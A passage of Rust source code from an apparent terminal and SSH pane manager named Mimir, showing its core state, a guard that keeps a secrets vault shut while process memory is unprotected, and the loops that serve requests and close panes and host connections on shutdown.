const DELETIONS_TAKEN_IN: &str = "vault_deletions_taken_in";

/// The word of the entry written when the file of the count of wrong
/// master passwords is no count ([`Vault::when_attempts_are_damaged`]); one
/// of `crate::audit::VAULT_ACTIONS`.
const ATTEMPTS_DAMAGED: &str = "vault_attempts_damaged";

/// Whose input a request of this source is: among what the window sends as
/// the user's, a report of the mouse is no typing
/// (`InputSource::of_window`).
fn source_of(source: InputSource, request: &Request) -> InputSource {
    match (source, request) {
        (InputSource::User, Request::Input { bytes, .. }) => InputSource::of_window(bytes),
        _ => source,
    }
}

/// The answer to an upload whose file is on the host while its path could
/// not be typed into the pane, which takes no input right now. The code is
/// that of input that was not taken, so that the window shows it in the
/// pane like any other.
fn upload_not_typed(path: &str) -> Response {
    error(
        ErrorCode::Busy,
        format!(
            "the file is on the host as {path}, but its path was not typed: the pane takes no input right now"
        ),
    )
}

fn stopped() -> Response {
    error(ErrorCode::Stopped, "the core has stopped")
}

/// What is noted of the way of a profile that a pane is opened on. Under a
/// valid seal the file of known hosts was not shown to the user, so its
/// digest is noted only while it is as sealed.
fn way_to_note(
    used: &crate::profiles::ProfileUse,
    WaySeen {
        known_hosts,
        settings,
        ..
    }: &WaySeen,
) -> crate::last_ways::Way {
    let (host, jumps) = crate::last_ways::hops_of(used.profile());
    let shown = used.unverified().is_some();
    let as_sealed = known_hosts.0 == mimir_proto::ssh::KnownHostsCheck::AsSealed;
    crate::last_ways::Way {
        host,
        jumps,
        known_hosts: (shown || as_sealed)
            .then(|| crate::last_ways::digest_seen(known_hosts))
            .flatten(),
        settings: settings.clone(),
    }
}

fn error(code: ErrorCode, message: impl Into<String>) -> Response {
    Response::Error {
        code,
        message: message.into(),
    }
}

struct State {
    options: CoreOptions,
    /// The way back into the core's own queue, for work that left it to
    /// read the disk. It does not keep the core alive.
    back: mpsc::WeakSender<Envelope>,
    /// The hosts that panes were opened on, by the id of their profile,
    /// each with the profile it was made from.
    ssh_hosts: HashMap<String, (SshProfile, Arc<SshHost>)>,
    /// What vouches, by profile, for the profile a host of `ssh_hosts` was
    /// last opened with, when a stored secret or key is handed out for its
    /// login (`crate::profiles::Vouch`).
    profile_vouches: HashMap<String, crate::profiles::Vouch>,
    /// The questions about their way that panes ask, by pane
    /// (`docs/SPEC.md`, "Dein eigenes Verbinden mit einem Profil ohne
    /// gültiges Siegel").
    way_questions: HashMap<PaneId, WayQuestion>,
    /// The way of each profile the user said yes to in this run, by the id
    /// of the profile. In memory alone: another way of the same profile is
    /// asked about, and so is every one after a restart.
    confirmed_ways: HashMap<String, WayAsked>,
    /// Where each profile led the last time, for the words of the question.
    last_ways: crate::last_ways::LastWays,
    /// Hosts whose profile has changed since. Their connections end with
    /// their last pane.
    retired: RetiredHosts,
    /// The host of every pane that is not on this machine.
    pane_hosts: HashMap<PaneId, Arc<SshHost>>,
    /// The SSH profiles on disk.
    profiles: Profiles,
    /// The sessions on hosts that the next run opens again.
    host_sessions: HostSessions,
    /// The panes that ran isolated and the marks of their sessions, and
    /// the panes that are isolated now (`crate::isolated_panes`).
    isolated_panes: crate::isolated_panes::IsolatedPanes,
    ssh_directory: Option<PathBuf>,
    /// Where the profiles of the Go version would be.
    go_profiles: Option<PathBuf>,
    /// The vault of secrets, if the core has a place for one.
    vault: Option<Arc<Vault>>,
    /// Tells the window of every lock of that vault. It listens for as
    /// long as it is here.
    lock_teller: Option<Arc<LockTeller>>,
    /// Whether a vault was seen in this run: the one latch of the record
    /// and the seals (`crate::vault_seen`). Seen and not set up now is a
    /// missing vault (`VaultStatus::Missing`).
    vault_seen: crate::vault_seen::VaultSeen,
    /// The second witness that a vault existed (`crate::vault_marker`).
    vault_markers: crate::vault_marker::VaultMarkers,
    /// The pane that is opened right now shows a session the user had
    /// isolated: it says so itself, before it says that it is there
    /// (`pane::start`). Set around the one call that opens it and nowhere
    /// else.
    begins_isolated: bool,
    /// Where it begins isolated: no entry says that the isolation of its
    /// session stood, and nothing proves that it did not. Set with it.
    begins_unproven: bool,
    /// The panes that have taken text (`core/typed_into.rs`).
    typed_into: typed_into::TypedInto,
    /// The panes a text for an agent is on its way into
    /// (`core/talk_to.rs`).
    talks: talk_to::Talks,
    /// The record of the isolated panes, read only (`isolation_read.rs`).
    isolation: Arc<dyn crate::isolation_read::IsolationRecords>,
    /// The pane that is opened right now enters a session a pane ran
    /// isolated in, or one nobody can say that of: everything up to that
    /// moment is closed to clients ([`State::adopt`]). Set around the one
    /// call that opens it, like `begins_isolated`.
    begins_closed: Option<mimir_proto::ClosedWhy>,
    /// The pane that is opened right now gets a session tmux itself said
    /// is not there yet: a pane of this run, not one that came back.
    enters_new: bool,
    /// The sessions of this machine that panes of this run made
    /// ([`entered`]): of these it is known what ran in them. The same for
    /// hosts is kept with the record (`IsolatedPanes::made_on_host`).
    made_here: Vec<crate::isolated_panes::pane_records::Made>,
    /// What tells the session of a pane of this machine from every other, by
    /// the word of the pane's own client of tmux.
    pane_made: HashMap<PaneId, crate::isolated_panes::pane_records::Made>,
    /// The window was told that sessions of before begin closed.
    said_unproven: bool,
    /// When the window was told last of a program that was turned away, for
    /// each of the two reasons.
    told_away: Arc<Mutex<[Option<std::time::Instant>; 2]>>,
    /// The sources of secrets of this run: the vault and, if the run
    /// reaches it, the system's keyring. A profile names its own.
    sources: Sources,
    /// Mimir as the password helper of `ssh`, if the core serves its
    /// socket. It ends with the core.
    askpass: Option<Arc<AskpassServer>>,
    /// The directory of the short-lived files of logins with an SSH key of
    /// Mimir's, if this run has one.
    ssh_key_runtime: Option<RuntimeDir>,
    /// The hardware key of this run behind its one guard, if the run can
    /// talk to one. Whoever holds the lock is at the key, for as long as
    /// the key takes: never the core's own task.
    key: Option<Arc<Mutex<KeyGuard>>>,
    /// That a hardware key was proved, until the new one is plugged in.
    key_grant: Arc<KeyGrant>,
    /// The machine the programs run on.
    host: Arc<dyn Host>,
    events: mpsc::Sender<Event>,
    panes: HashMap<PaneId, PaneHandle>,
    /// The tmux sessions that panes of this core show, by pane.
    sessions: HashMap<PaneId, String>,
    /// The session on its host that the pane of an SSH profile was opened
    /// for, by pane. Whether the host keeps it is the host's to say.
    remote_sessions: HashMap<PaneId, String>,
    /// The mark in the environment of the shell of every pane on a host,
    /// by pane: by it the host finds that shell if it runs without a
    /// session. Never shown, logged or put into a message.
    pane_marks: HashMap<PaneId, PaneMark>,
    /// The mark in the environment of the program of every pane on this
    /// machine, by pane. A hook names it; never shown, logged or put into
    /// a message.
    local_marks: HashMap<PaneId, PaneMark>,
    /// What the panes on this machine run in (`docs/SPEC.md`, "Laufzeit
    /// eines Panes").
    runtimes: runtimes::Runtimes,
    /// Another mark a hook in a pane on this machine named, by pane, once
    /// that pane was proven for it by its processes: the mark of a session
    /// that an earlier run of Mimir opened. From then on the mark claims
    /// the pane like its own.
    adopted_marks: HashMap<PaneId, PaneMark>,
    /// What the hooks of the agent in each pane on this machine said.
    /// Nothing that was said; it goes with the pane and with the agent.
    hook_states: HashMap<PaneId, HookState>,
    /// The calls of agents that the checking hook holds until somebody who
    /// may answer says yes or no ([`held_calls`]). In memory, for this run.
    held: held_calls::HeldCalls,
    /// The seals of this core, for whether its vault waits to be opened: then
    /// no call is held, and no key is pressed.
    held_seals: crate::seal::Seals,
    /// The answers given in Mimir to questions that also stand in the
    /// terminal of a pane, for the one key the core presses there
    /// ([`terminal_key`]). In memory, for this run.
    terminal: terminal_key::TerminalAnswers,
    /// What the checking hook decided for the agent of each pane in this
    /// run: counts and the rule of the last decision, never a call. It goes
    /// with the pane; only the window is told (`Request::ListChecks`).
    check_counts: HashMap<PaneId, PaneChecks>,
    /// The socket of the hooks, if the core serves one.
    hook_socket: Option<PathBuf>,
    /// Whether the hooks still find it there ([`question_doubt`]).
    hook_watch: Option<crate::hook_server::SocketWatch>,
    /// What the sockets for the hooks of SSH hosts need, if the core serves
    /// hooks at all.
    hook_serving: Option<HookServing>,
    /// The last plan for the hooks of the host of each profile, by profile,
    /// with its token: what the user's yes carries out.
    host_plans: HashMap<String, Planned>,
    /// The server of the hooks, until the core stops.
    hook_task: Option<tokio::task::JoinHandle<()>>,
    /// The program of every pane that the core started itself in a
    /// terminal of its own, by pane.
    processes: HashMap<PaneId, ProcessNumber>,
    /// What the last round over the agents of all panes read of the
    /// session of each pane's agent: the stamp of the file and the state
    /// found in it, and nothing that was said. It goes with the pane, with
    /// the agent and with the file: after a round only what that round
    /// read is left.
    agent_states: HashMap<PaneId, agent::Remembered>,
    /// The agent of each pane as the last answer about all panes listed
    /// it: what a pane whose host does not answer a round is listed with,
    /// as far as its hooks tell what it does now. Nothing that was said;
    /// it goes with the pane.
    last_agents: HashMap<PaneId, PaneAgent>,
    /// Who waits for the round over the agents of all panes that is under
    /// way; `None` while none is.
    agent_askers: Option<Vec<oneshot::Sender<Response>>>,
    /// What keeps the state of the agents true between rounds: the
    /// questions to slow hosts, the ends of session files the panels
    /// read, the times of the rounds ([`agent_state`]).
    agent_more: agent_state::AgentMore,
    /// The profiles whose hosts are not asked about agents although they
    /// were made from a profile that asked for it: the user has switched
    /// that off since, or deleted the profile. Until the next pane is
    /// opened for the profile; the profile is read from the disk then.
    agents_unwanted: HashSet<String>,
    /// Where the number of the next pane comes from: never one given
    /// before on this device, also not in an earlier run.
    numbers: PaneNumbers,
    /// The record of what the agents did, if the core has a place for it.
    record_store: Option<Arc<RecordStore>>,
    /// What is written into the record: entries and marks of isolation, in
    /// the order the core heard of them.
    record_line: crate::in_order::InOrder,
    /// The level of the record for the panes on this machine.
    record_local: Arc<crate::record_level::Local>,
    /// How many entries of each pane came in the current second.
    record_rate: RecordRate,
    /// Those beyond the rate that the record does not say yet.
    record_too_many: TooMany,
    /// Entries dropped since the start: beyond the rate, or kept by no
    /// level.
    record_dropped: u64,
    /// The store of the entries, for the level of the record of this
    /// machine.
    data_store: Option<Arc<crate::store::Store>>,
    /// The place of the entries as it was found at the start: for what has
    /// to tell a place that cannot be used from no place
    /// (`crate::data_place`).
    data_place: crate::data_place::DataPlace,
    /// The core's own log (`crate::security_log`): what the user did with
    /// the vault and the record is written there.
    core_log: SecurityLog,
    /// When the ends of the logs were last kept in the vault
    /// ([`crate::log_ends`]).
    ends_kept: Option<std::time::Instant>,
    /// After how long without use the vault locks itself, as the user
    /// chose, and whether that is the user's word
    /// ([`crate::vault_lock::in_force`] says what holds). Set where the
    /// choice is written and after each opening, away from the core.
    auto_lock: Arc<Mutex<crate::vault_lock::AutoLockSetting>>,
    /// Whether this run can read the clock that counts a suspend.
    suspend_watched: bool,
    /// Whether the subscriptions to logind and to the screen saver stand now,
    /// and whether a screen lock was heard there, as their watchers last said
    /// to the watch over the vault, which writes it
    /// ([`crate::vault_watch`]).
    screen_locks: Arc<ScreenLocks>,
    /// Whether this run was started to listen to logind at all
    /// ([`CoreOptions::screen_lock_bus`]).
    screen_lock_asked: bool,
    /// What the protection of this process's memory did at its start, and
    /// whether the user chose to open the vault without it in this run.
    memory: MemoryGuard,
    /// Starts the programs of panes on this machine, away from this task
    /// ([`start`]).
    starter: start::Starter,
}

/// Whether the vault may be opened in this run as Mimir's own memory is
/// protected (`docs/SPEC.md`, "Tresor ohne Schutz des Speichers"): what
/// the protection did at the start ([`CoreOptions::memory`]), and the
/// user's choice on the page "Vault" to open the vault without it. The
/// choice lives in memory only, shared by every clone: it is never
/// written, and the next start asks again.
#[derive(Debug, Clone)]
struct MemoryGuard {
    hardened: Hardened,
    open_anyway: Arc<std::sync::atomic::AtomicBool>,
    /// Why the way the process was started shuts the vault for this run
    /// ([`CoreOptions::vault_shut_by_start`]). No choice of the user lifts
    /// it.
    shut_by_start: Option<Arc<str>>,
}

impl MemoryGuard {
    fn new(hardened: Hardened, shut_by_start: Option<String>) -> Self {
        Self {
            hardened,
            open_anyway: Arc::new(std::sync::atomic::AtomicBool::new(false)),
            shut_by_start: shut_by_start.map(Arc::from),
        }
    }

    /// As the page shows it.
    fn view(&self) -> VaultMemory {
        VaultMemory {
            not_dumpable: self.hardened.not_dumpable,
            no_core_file: self.hardened.no_core_file,
            open_anyway: self.open_anyway.load(std::sync::atomic::Ordering::SeqCst),
            shut_by_start: self.shut_by_start.is_some(),
            swap: match self.hardened.swap {
                crate::swap::Swap::None => mimir_proto::VaultSwap::None,
                crate::swap::Swap::Kept => mimir_proto::VaultSwap::Kept,
                crate::swap::Swap::OnDisk => mimir_proto::VaultSwap::OnDisk,
                crate::swap::Swap::Unknown => mimir_proto::VaultSwap::Unknown,
            },
            // As tried at the start, and as this run had to keep its keys
            // since: asked anew each time the page asks.
            key_memory: match (self.hardened.key_memory, crate::secrets::key_memory()) {
                (crate::secrets::KeyMemory::Locked, crate::secrets::KeyMemory::Locked) => {
                    mimir_proto::VaultKeyMemory::Locked
                }
                (crate::secrets::KeyMemory::NotLocked, _)
                | (_, crate::secrets::KeyMemory::NotLocked) => {
                    mimir_proto::VaultKeyMemory::NotLocked
                }
                (crate::secrets::KeyMemory::NotLockedLimit, _)
                | (_, crate::secrets::KeyMemory::NotLockedLimit) => {
                    mimir_proto::VaultKeyMemory::NotLockedLimit
                }
            },
        }
    }

    /// The one check before the vault is opened, set up or given a new
    /// master password (which reads every secret for the new key): the
    /// memory is protected, or the user chose so for this run. Asked
    /// before any key is made from what was typed, so that nothing of the
    /// vault is ever in an unprotected memory without that choice.
    fn lets_open(&self) -> Result<(), Response> {
        // How the process was started comes first, and "open anyway" does
        // not lift it: code of somebody else's choice may be in here.
        if let Some(reason) = &self.shut_by_start {
            return Err(error(ErrorCode::Unavailable, reason.to_string()));
        }
        if self.view().may_open() {
            Ok(())
        } else {
            Err(error(
                ErrorCode::MemoryUnprotected,
                "Mimir's memory is not protected in this run: the vault is not opened \
                 unless the user chooses so on the page Vault",
            ))
        }
    }

    /// The user's choice to open the vault in this run all the same: in
    /// the core's own log first, and without that entry it does not hold.
    /// Refused where the memory is protected: there is nothing to choose.
    fn open_anyway(&self, log: Option<&AuditLog>) -> Result<(), Response> {
        // Nothing to choose where the start shuts the vault: the choice
        // would be logged and change nothing.
        if let Some(reason) = &self.shut_by_start {
            return Err(error(ErrorCode::Unavailable, reason.to_string()));
        }
        if self.hardened.is_whole() {
            return Err(error(
                ErrorCode::Invalid,
                "Mimir's memory is protected in this run: there is nothing to open anyway",
            ));
        }
        // What follows cannot fail, so it owes the log no second entry.
        log.and_then(|log| {
            log.record(&crate::vault_lock::vault_entry(OPENED_UNPROTECTED))
                .ok()
        })
        .ok_or_else(|| error(ErrorCode::Unavailable, VAULT_NOT_LOGGED))?;
        self.open_anyway
            .store(true, std::sync::atomic::Ordering::SeqCst);
        Ok(())
    }
}

/// The word of the entry [`MemoryGuard::open_anyway`] writes; one of
/// `crate::audit::VAULT_ACTIONS`.
const OPENED_UNPROTECTED: &str = "vault_opened_unprotected";

/// The word of the entry the core writes when, at the first start since
/// entries that give a right need the user's word without a vault, it took
/// over what was there (`crate::seal::Seals::take_over_once`).
const RIGHTS_TAKEN_OVER: &str = "rights_taken_over";

/// How long the panes get to end when the core stops: a program that does
/// not end at a hangup is killed after two seconds, and a tmux client gets
/// five to hand over what was typed.
const PANES_END: std::time::Duration = crate::deadlines::END_PANES;
/// How long the connections to all hosts get to end after that.
const HOSTS_END: std::time::Duration = crate::deadlines::END_HOSTS;
/// How long the window gets to hear that the core failed, before the core
/// ends what is left of it.
const LAST_WORD: std::time::Duration = std::time::Duration::from_secs(5);

/// The core's task: serves until the core is to stop, then ends what it
/// holds.
///
/// If something in the serving panics, the window is told first
/// ([`Event::CoreFailed`]), while the panes are still there, so that the
/// word comes before the end of every pane. Then the same end follows as for
/// a core that was stopped: sessions in tmux go on, and nothing is started
/// anew. What the state was in the middle of does not matter for that: the
/// end only takes panes and connections out of it.
///
/// Before that word, and before anything else, the vault is locked for the
/// rest of the run: the vault is open only while this task is there
/// (finding R1 of the seventh review). After an ordinary stop it is locked
/// as the last thing, so that what the end still writes is sealed.
///
/// What locks the vault by time, at a suspend and at a screen lock is not
/// this task but the watch on a thread of its own (`beat`,
/// [`crate::vault_watch`]): a task that stands still locks nothing.
async fn run(
    mut state: State,
    mut envelopes: mpsc::Receiver<Envelope>,
    beat: crate::vault_watch::Beat,
) {
    let vault =
        crate::vault_lock::OpenWithTheCore::new(state.vault.clone(), state.lock_teller.clone());
    let served = unless_it_panics(serve(&mut state, &mut envelopes, &beat)).await;
    // No turn comes any more, and that is no stall: the end has its own
    // deadlines.
    beat.ending();
    // Whoever asks from here on hears that the core has stopped.
    drop(envelopes);
    let done = match served {
        Ok(done) => done,
        Err(Panicked) => {
            vault.end(VaultLockReason::CoreEnded);
            let told = state.events.send(Event::CoreFailed {});
            let _ = tokio::time::timeout(LAST_WORD, told).await;
            None
        }
    };
    let (record, core_log) = (state.record_store.clone(), state.core_log.clone());
    let kept_in = state.vault.clone();
    let too_many = state.record_too_many.rest();
    finish(state).await;
    // After the panes, whose last lines may still have come.
    let _ = tokio::task::spawn_blocking(move || {
        if let Some(record) = &record {
            for missed in &too_many {
                record.too_many(missed, crate::record_clock::now_ms());
            }
            record.ends(crate::hook_server::now_ms());
        }
        // What could not be written so far: the last try of this run.
        core_log.catch_up();
        let log = core_log.log();
        if let Some(vault) = kept_in.filter(|vault| vault.is_open()) {
            keep_ends(Some(&vault), record.as_deref(), log.as_deref());
        }
    })
    .await;
    // The user ended Mimir: nothing to tell or to write about it.
    vault.end(VaultLockReason::Asked);
    // The watch ends with the vault locked for good, not before.
    drop(beat);
    if let Some(done) = done {
        let _ = done.send(());
    }
}

/// Something panicked. In the program the panic has said where, and never
/// what (`crate::panic_words`).
struct Panicked;

/// Runs `work`, the serving of the core, to its end, or until it panics.
/// Every poll of it is marked as the core's own task: no program is started
/// in it ([`crate::spawn::on_core_task`]).
async fn unless_it_panics<T>(work: impl Future<Output = T>) -> Result<T, Panicked> {
    let mut work = std::pin::pin!(work);
    std::future::poll_fn(|context| {
        let polled = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            crate::spawn::on_core_task(|| work.as_mut().poll(context))
        }));
        match polled {
            Ok(polled) => polled.map(Ok),
            Err(_) => std::task::Poll::Ready(Err(Panicked)),
        }
    })
    .await
}

/// Answers requests until the core is to stop: then what is to be told once
/// it has, or `None` if the last handle is gone.
async fn serve(
    state: &mut State,
    envelopes: &mut mpsc::Receiver<Envelope>,
    beat: &crate::vault_watch::Beat,
) -> Option<oneshot::Sender<()>> {
    // The watch over the vault counts the turns of this loop: one at
    // least for each of its looks, also when nothing is asked. Whether the
    // vault is to be locked is the watch's to see, on its own thread.
    // An interval of no time at all is none.
    let every = state.options.core_watch.every;
    let mut turn = tokio::time::interval(every.max(std::time::Duration::from_millis(1)));
    turn.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    loop {
        beat.stamp();
        let next = tokio::select! {
            envelope = envelopes.recv() => envelope,
            _ = turn.tick() => {
                // The logs are looked at on a thread of their own: nothing
                // of it waits here.
                state.each_minute(std::time::Instant::now());
                continue;
            }
        };
        match next {
            Some(Envelope::Request(request, stamp, reply)) => state.handle(request, stamp, reply),
            Some(Envelope::Talk(wanted, reply)) => state.talk_to(wanted, reply),
            Some(Envelope::TalkWrite(write, reply)) => state.write_of_a_talk(write, reply),
            Some(Envelope::OpenOnHost {
                profile,
                session,
                size,
                test,
                isolated,
                was_isolated,
                is_unproven,
                as_marked,
                once,
                seen,
                reply,
            }) => {
                let said = (once, *seen);
                let isolated = isolated || was_isolated;
                // The word that it was isolated goes the way the pane's own
                // first word goes, in front of it: told beside it, it could
                // come after, with the queue of the events full or just by
                // which task ran first, and the pane was within reach of a
                // client for that moment (finding C10 of the review of 24
                // December 2026).
                state.begins_isolated = was_isolated;
                state.begins_unproven = is_unproven;
                state.begins_closed = as_marked.then_some(mimir_proto::ClosedWhy::SessionUnjudged);
                let opened = state.open_on_host(*profile, session, size, test, isolated, said);
                state.not_entering();
                let _ = reply.send(opened);
            }
            Some(Envelope::WayConfirmed {
                question,
                test,
                columns,
                rows,
                reply,
            }) => {
                let WayQuestion {
                    profile,
                    asked,
                    session,
                    shown: _,
                    asks_about_shell: _,
                } = *question;
                state.confirmed_ways.insert(profile.clone(), asked);
                let way = if test { Way::Test } else { Way::Pane };
                state.open_ssh_pane(profile, session, columns, rows, way, None, reply);
            }
            Some(Envelope::Reopen {
                session,
                directory,
                anew,
                at_home,
                shown,
                columns,
                rows,
                isolated,
                reply,
            }) => {
                // The pane begins as the marks of the session's name say:
                // `open_pane` takes that along until the pane is there.
                state.enters_here(&session, shown);
                let reopened = Some((anew, at_home));
                let session = Some(session);
                state.open_pane(
                    None, directory, session, columns, rows, isolated, reopened, reply,
                );
            }
            Some(Envelope::OpenMarked(marked)) => state.opened_marked(*marked),
            Some(Envelope::AgentsFound(found)) => state.agents_found(found),
            Some(Envelope::HookCandidates { mark, reply }) => {
                let _ = reply.send(state.hook_candidates(&mark));
            }
            Some(Envelope::IsBox { process, reply }) => state.tell_whether_box(process, reply),
            Some(Envelope::HookEvent {
                pane,
                mark,
                event,
                at_ms,
                sender,
            }) => state.hook_event(pane, mark, &event, at_ms, sender),
            Some(Envelope::AnswerDelivered {
                pane,
                keys,
                is_the_users,
                enter,
            }) => {
                if let Some(enter) = enter {
                    state.user_entered(pane, enter);
                }
                state.answer_seen(pane, keys, is_the_users);
            }
            Some(Envelope::FrontAtEnter { pane, enter, agent }) => {
                state.agent_got_the_enter(pane, enter, agent);
            }
            Some(Envelope::CheckerWasSilent { pane, ago, reply }) => {
                let _ = reply.send(state.checker_was_silent(pane, ago));
            }
            Some(Envelope::NoHookTells { pane, at, heard }) => {
                state.user_entered_unheard(pane, at, &heard);
            }
            Some(Envelope::RemoteHookLost {
                profile,
                pane,
                lines,
            }) => state.hook_lines_lost(&profile, pane, lines),
            Some(Envelope::RemotePane {
                profile,
                mark,
                reply,
            }) => {
                let _ = reply.send(state.remote_pane(&profile, &mark));
            }
            Some(Envelope::RemoteHookEvent {
                profile,
                pane,
                mark,
                event,
                at_ms,
            }) => state.remote_hook_event(&profile, pane, &mark, &event, at_ms),
            Some(Envelope::SessionMark { pane, mark }) => state.session_mark(pane, mark),
            Some(Envelope::Checked {
                site,
                pane,
                verdict,
                mode,
                about,
                at_ms,
            }) => {
                // The record hears of a mode when it begins, once.
                if let Some(mode) = state.checked(pane, verdict, mode, &about) {
                    // No time of the record goes back.
                    let at_ms = crate::record_clock::not_before(at_ms);
                    let level = state.record_level(&site);
                    let entry = record::mode_entry(mode, level, pane.0, &site, at_ms);
                    if entry.is_some() {
                        state.keep_record(pane, entry, at_ms);
                    }
                }
            }
            Some(Envelope::HookAsked {
                pane,
                rule,
                about,
                reply,
            }) => {
                let _ = reply.send(state.hook_asked(pane, rule, &about));
            }
            Some(Envelope::HookSettled {
                pane,
                call,
                by,
                reply,
            }) => {
                state.hook_settled(pane, &call, by);
                let _ = reply.send(());
            }
            Some(Envelope::HookHolds { pane, call }) => state.hook_holds(pane, &call),
            Some(Envelope::LocalHooksLost(pane)) => state.local_lines_lost(pane),
            Some(Envelope::HoldCall { put, reply }) => {
                let _ = reply.send(state.hold_call(*put));
            }
            Some(Envelope::HeldOver { question, why }) => state.held_over(question, why),
            Some(Envelope::FrontForKey { pane, call, agent }) => {
                state.front_for_a_key(pane, &call, &agent);
            }
            Some(Envelope::TerminalAnswer { pane, call, yes }) => {
                state.terminal_answered(pane, call, yes);
            }
            Some(Envelope::TerminalDoubt { pane, call }) => {
                state.terminal_distrusted(pane, &call);
            }
            #[cfg(test)]
            Some(Envelope::OnHost(pane, host, mark)) => {
                state.pane_hosts.insert(pane, host);
                state.pane_marks.insert(pane, mark);
            }
            #[cfg(test)]
            Some(Envelope::IsTheUsers(pane, reply)) => {
                let known = state.own_question_stands(pane);
                let _ = reply.send((state.enter_is_the_users(pane), known));
            }
            #[cfg(test)]
            Some(Envelope::AllIsLookedAt(reply)) => {
                let _ = reply.send(Arc::strong_count(&state.agent_more.watched) == 1);
            }
            #[cfg(test)]
            Some(Envelope::CameBack(pane)) => state.came_back(pane, true),
            #[cfg(test)]
            Some(Envelope::ForgetHeard(pane)) => {
                state.hook_states.remove(&pane);
                state.check_counts.remove(&pane);
                state.pane_gone(pane);
            }
            Some(Envelope::Record {
                site,
                pane,
                record,
                at_ms,
            }) => {
                // No time of the record goes back (`crate::record_clock`).
                let at_ms = crate::record_clock::not_before(at_ms);
                let level = state.record_level(&site);
                let entry = record.entry(level, pane.0, &site, at_ms);
                state.keep_record(pane, entry, at_ms);
            }
            Some(Envelope::RecordCheck {
                site,
                pane,
                call,
                verdict,
                at_ms,
            }) => {
                let at_ms = crate::record_clock::not_before(at_ms);
                let level = state.record_level(&site);
                let entry = record::check_entry(&call, &verdict, level, pane.0, &site, at_ms);
                // A verdict without a decision is no entry, and no drop.
                if entry.is_some() {
                    state.keep_record(pane, entry, at_ms);
                }
            }
            Some(Envelope::PlanMade { planned, reply }) => {
                let response = Response::HostHooksPlan {
                    plan: Box::new(planned.plan.clone()),
                };
                state
                    .host_plans
                    .insert(planned.plan.profile.clone(), *planned);
                let _ = reply.send(response);
            }
            Some(Envelope::Started {
                opened,
                arrived,
                after,
                reply,
            }) => {
                let _ = reply.send(after(&mut *state, *opened, arrived));
            }
            #[cfg(test)]
            Some(Envelope::Panic) => panic!("a test has the core fail"),
            #[cfg(test)]
            Some(Envelope::Hang(until)) => {
                let _ = until.recv();
            }
            Some(Envelope::Stop(done)) => return Some(done),
            // The last handle is gone.
            None => return None,
        }
    }
}

/// Ends what the core holds, within [`PANES_END`] and [`HOSTS_END`]. What
/// has not ended by then is left to the system, which closes every terminal
/// and every pipe with the program: no session in tmux ends by that.
async fn finish(mut state: State) {
    // No hook is taken any more, and the socket goes.
    if let Some(task) = state.hook_task.take() {
        task.abort();
        let _ = task.await;
    }
    // Every isolation that stands ends as one whose pane went: a quit in
    // order leaves no entry without an end (`crate::isolated_panes`).
    let isolated = state.isolated_panes.clone();
    let _ =
        tokio::task::spawn_blocking(move || State::isolations_end_with_the_core(&isolated)).await;
    let closing: Vec<_> = state
        .panes
        .into_values()
        .map(|pane| {
            let (reply, closed) = oneshot::channel();
            // Programs in tmux sessions go on without this core.
            pane.close(Closing::Leave, reply);
            closed
        })
        .collect();
    let _ = tokio::time::timeout(PANES_END, async {
        for closed in closing {
            let _ = closed.await;
        }
    })
    .await;
    // No connection is left behind: what was shared ends with the core.
    // Programs in tmux sessions on a host do not hang on it. All hosts at
    // once: one that does not answer takes nothing from the others.
    let mut hosts = tokio::task::JoinSet::new();
    for (_, host) in state.ssh_hosts.into_values() {
        hosts.spawn(async move { host.disconnect().await });
    }
    let mut retired = state.retired;
    let _ = tokio::time::timeout(HOSTS_END, async {
        tokio::join!(retired.end_all(), async {
            while hosts.join_next().await.is_some() {}
        });
    })
    .await;
}

impl State {
    /// Answers a request, or hands it to the pane that answers it. Never
    /// waits, so that one pane cannot hold up the others.
    fn handle(&mut self, request: Request, stamp: Stamp, reply: oneshot::Sender<Response>) {
        if let Some(refused) = self.typed_into.takes(&request, stamp, &self.panes) {
            let _ = reply.send(refused);
            return;
        }
        // A line begun beside a dialog changes what the window says of it.
        if let Some(pane) = typed_into::TypedInto::goes_to(&request) {
            self.keys_looked_at(pane);
        }
        let (pane, command) = match request {
            // The same way as every other pane, with the wish beside it.
            Request::OpenPaneIn {
                runtime,
                command,
                directory,
                session,
                columns,
                rows,
            } => {
                self.runtimes.ask(session.as_deref(), Some(runtime));
                self.open_here(command, directory, session, columns, rows, reply);
                return;
            }
            Request::SetPaneRuntime { runtime } => {
                self.runtimes.set(runtime);
                let _ = reply.send(Response::Done);
                return;
            }
            Request::PaneRuntimes {} => {
                self.tell_runtimes(reply);
                return;
            }
            Request::OpenPane {
                command,
                directory,
                session,
                columns,
                rows,
            } => {
                self.runtimes.ask(session.as_deref(), None);
                self.open_here(command, directory, session, columns, rows, reply);
                return;
            }
            Request::ReopenPane {
                session,
                directory,
                columns,
                rows,
                isolated,
            } => {
                self.runtimes.ask(Some(&session), None);
                self.reopen_pane(session, directory, columns, rows, isolated, reply);
                return;
            }
            Request::UploadToPane { pane, source } => {
                self.upload_to_pane(pane, source, reply);
                return;
            }
            Request::ClosePane { pane } => {
                // The session of the pane ends with it. Its marks retire
                // once the pane has closed and tmux itself says that the
                // session is over: to the pane's own client, which ends it
                // by tmux's id of it, or in its list (`closed::Ended`).
                let retiring = self.session_to_retire(pane);
                self.pane_goes(pane);
                match self.forget_pane(pane) {
                    Some(handle) => match retiring {
                        None => handle.close(Closing::End, reply),
                        Some(retiring) => {
                            let killed = handle.session_killed();
                            let (done, closed) = oneshot::channel();
                            handle.close(Closing::End, done);
                            tokio::spawn(async move {
                                // Who asked hears as before; a pane that
                                // answers nothing leaves them without an
                                // answer, as before.
                                if let Ok(response) = closed.await {
                                    let _ = reply.send(response);
                                }
                                // Only on tmux's own word to the pane.
                                if killed.load(std::sync::atomic::Ordering::SeqCst) {
                                    retiring.over().await;
                                }
                            });
                        }
                    },
                    None => {
                        let _ = reply.send(unknown(pane));
                    }
                }
                return;
            }
            Request::DetachPane { pane } => {
                let Some(handle) = self.panes.get(&pane) else {
                    let _ = reply.send(unknown(pane));
                    return;
                };
                // Only a program in a session runs on without its pane. The
                // pane says whether its program is in one right now: one
                // on a host that has not reached its session yet, one whose
                // host keeps none and one that has ended are not.
                let named =
                    self.sessions.contains_key(&pane) || self.remote_sessions.contains_key(&pane);
                if !named || !handle.in_session() {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "the pane is not held in a session that outlives it; nothing was closed",
                    ));
                    return;
                }
                // As when the core stops: the tmux client detaches, and the
                // session stays remembered, with the marks of its panes.
                self.pane_goes(pane);
